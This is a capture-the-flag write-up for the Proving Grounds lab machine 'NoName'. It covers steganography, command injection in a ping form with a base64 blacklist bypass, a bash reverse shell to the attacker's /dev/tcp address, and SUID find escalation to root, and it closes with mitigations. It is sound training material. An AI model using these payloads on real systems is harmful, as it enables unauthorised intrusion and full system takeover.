# 🎭 NoName — CTF | Proving Grounds

> _"A gallery with nothing to hide... except a shell."_

Writeup for the vulnerable machine **NoName** from [Proving Grounds](https://www.offsec.com/labs/). Full walkthrough from initial reconnaissance to **root**.

|  |  |
|---|---|
| **Platform** | Proving Grounds |
| **Difficulty** | Easy |
| **Techniques** | Web fuzzing · Steganography · Command injection · Blacklist/base64 bypass · Reverse shell · SUID `find` privesc |
| **Target IP** | `192.168.156.15` |
| **Attacker IP** | `192.168.45.157` (tun1) |

* * *

## 📑 Table of Contents

1. [Reconnaissance](#-1-reconnaissance)
2. [Web enumeration](#-2-web-enumeration)
3. [Steganography — the hidden page](#-3-steganography--the-hidden-page)
4. [Command injection](#-4-command-injection)
5. [Blacklist bypass with base64](#-5-blacklist-bypass-with-base64)
6. [Interactive shell (www-data)](#-6-interactive-shell-www-data)
7. [Privilege escalation — SUID find](#-7-privilege-escalation--suid-find)
8. [Loot — the flags](#-8-loot--the-flags)
9. [Attack chain summary](#-attack-chain-summary)
10. [Mitigations](#-mitigations)
11. [References](#-references)

* * *

## 🔍 1. Reconnaissance

We scan the target. The default `-sC` run hung on reverse-DNS the whole time (double VPN — DNS resolution never completes), so we re-ran with `-n` and a full port sweep.

```bash
nmap -n -Pn -p- --min-rate 2000 192.168.156.15
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

SSH and HTTP. Nothing to do on SSH yet, so we go straight to the web.

* * *

## 🌐 2. Web enumeration

The homepage is nothing special, so we fuzz for content.

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u 'http://192.168.156.15/FUZZ'
```

![ffuf directory fuzzing](assets/01-ffuf.png)

```
admin      [Status: 200, Size: 417]
index.php  [Status: 200, Size: 201]
```

`/admin` returns 200 and the app runs PHP — worth a look.

`/admin` is a **"HacLabs directory of gallery"** page — just a wall of images (parliament, a CTF banner, Spider-Man).

![admin gallery](assets/02-admin-gallery.png)

> ⚠ **Important detail:** An image gallery on a CTF box screams **steganography**. We pull the images down to work on them locally.

* * *

## 🖼 3. Steganography — the hidden page

First we confirm the images are clean JPEGs and try `steghide` on the first one — `ctf-01.jpg` comes back empty with a blank passphrase (dead end).

```bash
wget http://192.168.156.15/haclabs.jpeg
steghide extract -sf ctf-01.jpg      # Enter -> "could not extract any data"
exiftool haclabs.jpeg
```

![steghide ctf-01 + exiftool](assets/03-steghide-ctf01.png)

Then `steghide` on **`haclabs.jpeg`** with a blank passphrase — this one has something hidden. It drops `imp.txt`, which holds a base64 string:

```bash
steghide extract -sf haclabs.jpeg    # Enter (blank) -> wrote extracted data to "imp.txt"
more imp.txt
# c3VwZXJhZG1pbi5waHA=
echo -n "c3VwZXJhZG1pbi5waHA=" | base64 -d
# superadmin.php
```

![steghide reveals superadmin.php](assets/04-steghide-superadmin.png)

The steg payload points us at a **hidden page: `superadmin.php`**.

* * *

## 💉 4. Command injection

Browsing to `http://192.168.156.15/superadmin.php` — a single input box, **"Enter an IP to ping"**. A classic command-injection candidate.

![superadmin ping form](assets/05-superadmin-form.png)

We test whether our input lands as a raw argument by passing a flag — `127.0.0.1 -c 1`. It honors it and sends **only 1 packet**, so the input is appended to `ping` unquoted.

![argument injection](assets/06-arg-injection.png)

> ⚠ **Important detail:** Most separators (`;`, `&&`, `$()`, backticks) were blacklisted, but the **pipe survived**. `127.0.0.1 | id` executed:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![RCE as www-data](assets/07-id-wwwdata.png)

RCE as `www-data`.

* * *

## 🧱 5. Blacklist bypass with base64

The filter blocked most command names and characters outright — only single-word commands like `id`/`whoami` worked; anything with args or `/` failed. We bypass the whole blacklist by **base64-encoding the command** so the blocked strings never appear in the request, then decoding and piping to bash on the box:

```bash
echo -n 'ls /' | base64            # bHMgLw==
# payload in the box:
127.0.0.1 | echo -n 'bHMgLw==' | base64 -d | bash
```

![base64 ls bypass](assets/08-base64-ls.png)

A full filesystem listing comes back — the base64 channel runs arbitrary commands.

* * *

## 🐚 6. Interactive shell (www-data)

Time for a shell. We grab our VPN IP (on **tun1**, `192.168.45.157`), base64-encode a bash reverse shell, and fire it through the injection.

```bash
ip a                               # tun1 -> 192.168.45.157
echo -n 'bash -i >& /dev/tcp/192.168.45.157/443 0>&1' | base64
# YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjE1Ny80NDMgMD4mMQ==

# listener
nc -lvnp 443

# payload in the box
127.0.0.1 | echo -n 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjE1Ny80NDMgMD4mMQ==' | base64 -d | bash
```

![reverse shell payload](assets/09-revshell-payload.png)

The listener catches the shell as `www-data@lab-pg-20-ubuntu18-noname-242-106`.

![www-data shell caught](assets/10-shell-caught.png)

* * *

## 👑 7. Privilege escalation — SUID find

We enumerate for priv esc. `sudo -l` wants a password we don't have, so we go for SUID binaries instead:

```bash
find / -perm -4000 2>/dev/null
```

![SUID hunt → /usr/bin/find](assets/11-suid-find.png)

**`/usr/bin/find`** shows up with the SUID bit set — that's the ticket. SUID `find` is a straight [GTFOBins](https://gtfobins.github.io/gtfobins/find/#suid) win: it can spawn a shell that keeps its effective (root) privileges with `-p`.

![GTFOBins SUID find](assets/12-gtfobins-find.png)

> ⚠ **Important detail:** `-p` stops bash/sh from dropping the SUID privilege, so the spawned shell stays root. Omit it and you drop back to `www-data`.

```bash
find . -exec /bin/sh -p \; -quit
whoami
# root
```

![root shell](assets/13-root.png)

🎉 **We are root!**

* * *

## 🏁 8. Loot — the flags

Root's home has a troll (`flag3.txt` → "Your flag is in another file...") and the real root flag in `proof.txt`:

```bash
cd /root
cat flag3.txt     # Your flag is in another file...
cat proof.txt
```

**root / proof.txt:** `9b165cb233d8ca7bcfd96c7b22a8e47d`

![proof.txt](assets/14-proof.png)

The user flag lives in `/home/yash`. We also grab the scattered breadcrumbs (`flag1.txt` hints the haclabs password is in a hidden file, `flag2.txt` under `haclabs`):

```bash
cd /home/yash
cat local.txt
```

**user / local.txt:** `7b9cbf39e570e846a2878e35106f410c`

![local.txt](assets/15-local.png)

* * *

## 🧩 Attack chain summary

```
ffuf → /admin gallery  ──►  steghide haclabs.jpeg → superadmin.php
                                       │
                                       ▼
          superadmin.php ping → command injection ( | )
                                       │
                                       ▼
            base64 blacklist bypass → RCE (www-data)
                                       │
                                       ▼
           base64 bash reverse shell → www-data shell
                                       │
                                       ▼
          SUID /usr/bin/find -exec /bin/sh -p  ──►  🏁 ROOT
```

* * *

## 🛡 Mitigations

| Flaw | Recommendation |
|---|---|
| Hidden page revealed by steganography | Don't rely on hidden/obscure paths for access control (security through obscurity) |
| `ping` built from user input | Never pass user input to a shell; use safe APIs and validate strictly |
| Blacklist-only input filter | Blacklists are bypassable (pipe, base64); use allow-lists and avoid shell execution |
| SUID bit on `/usr/bin/find` | Never set SUID on binaries that can spawn shells; audit SUID binaries regularly |
| Over-privileged `www-data` | Apply least privilege so the web user cannot reach an escalation path |

* * *

## 📚 References

- [GTFOBins — find (SUID)](https://gtfobins.github.io/gtfobins/find/#suid)
- [PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- [steghide](https://steghide.sourceforge.net/)
- [Proving Grounds](https://www.offsec.com/labs/)
